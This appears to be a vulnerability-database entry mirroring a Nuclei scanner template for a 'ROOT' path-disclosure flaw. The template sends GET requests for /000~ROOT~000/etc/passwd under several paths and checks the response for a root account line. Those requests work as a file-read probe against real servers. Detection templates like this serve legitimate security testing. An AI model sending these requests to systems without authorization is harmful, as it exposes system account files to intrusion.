---
title: 'root-path-disclosure: ROOT - Path Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: root
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/root-path-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/MM7Bh-SshFWQsi0jA8SjRotUhGy6DrPBNmEFYzmspFhFfOjks9GAmNQePDtdeEXP_G2WhEgLr1nXCPI
references:
- https://owasp.org/www-community/attacks/Full_Path_Disclosure
- https://docs.brightsec.com/docs/full-path-disclosure
- https://github.com/advisories/GHSA-jgqf-hwc5-hh37
- https://probely.com/vulnerabilities/full-path-disclosure/
- https://www.twingate.com/blog/glossary/full-path-disclosure-attack
- https://learn.microsoft.com/en-us/answers/questions/1055711/how-to-resolve-path-disclosure-vulnerability-on-ii
- https://www.fortra.com/resources/vulnerabilities/directory-disclosure
- https://s4e.io/tools/root-path-disclosure-detection-scanner
- https://www.exploit-db.com/exploits/9898
- https://beaglesecurity.com/blog/vulnerability/full-path-disclosure.html
---

# root-path-disclosure: ROOT - Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MM7Bh-SshFWQsi0jA8SjRotUhGy6DrPBNmEFYzmspFhFfOjks9GAmNQePDtdeEXP_G2WhEgLr1nXCPI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：root
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Detects potential exposure of sensitive file paths like /000~ROOT~000/.

## PoC

```yaml
id: root-path-disclosure

info:
  name: ROOT - Path Disclosure
  author: soltanali0,ArganexEmad
  severity: high
  description: |
    Detects potential exposure of sensitive file paths like /000~ROOT~000/.
  metadata:
    verified: true
    max-request: 4
  tags: misconfig,exposure,info-leak,listing,lfr,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/home/000~ROOT~000/etc/passwd"
      - "{{BaseURL}}/000~ROOT~000/etc/passwd"
      - "{{BaseURL}}/OLDS/home/000~ROOT~000/etc/passwd"
      - "{{BaseURL}}/app/webroot/files/kcfinder/files/home/000~ROOT~000/etc/passwd"

    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "^root:.*:0:0:"

      - type: regex
        part: accept_ranges
        regex:
          - "bytes"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100cface6ef4dbf9b3956243f6375da0d1e2410283d03552ba3d82c79318bcd7842022100e8edb860c8280962a2af8a516da090c81fbcfb11a8dcb45d74045dadf1d811ea:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_root-path-disclosure-root-path-disclosure.yaml`](../../pocs/2025/2025_root-path-disclosure-root-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/root-path-disclosure.yaml
- https://owasp.org/www-community/attacks/Full_Path_Disclosure
- https://docs.brightsec.com/docs/full-path-disclosure
- https://github.com/advisories/GHSA-jgqf-hwc5-hh37
- https://probely.com/vulnerabilities/full-path-disclosure/
- https://www.twingate.com/blog/glossary/full-path-disclosure-attack
- https://learn.microsoft.com/en-us/answers/questions/1055711/how-to-resolve-path-disclosure-vulnerability-on-ii
- https://www.fortra.com/resources/vulnerabilities/directory-disclosure
- https://s4e.io/tools/root-path-disclosure-detection-scanner
- https://www.exploit-db.com/exploits/9898
- https://beaglesecurity.com/blog/vulnerability/full-path-disclosure.html
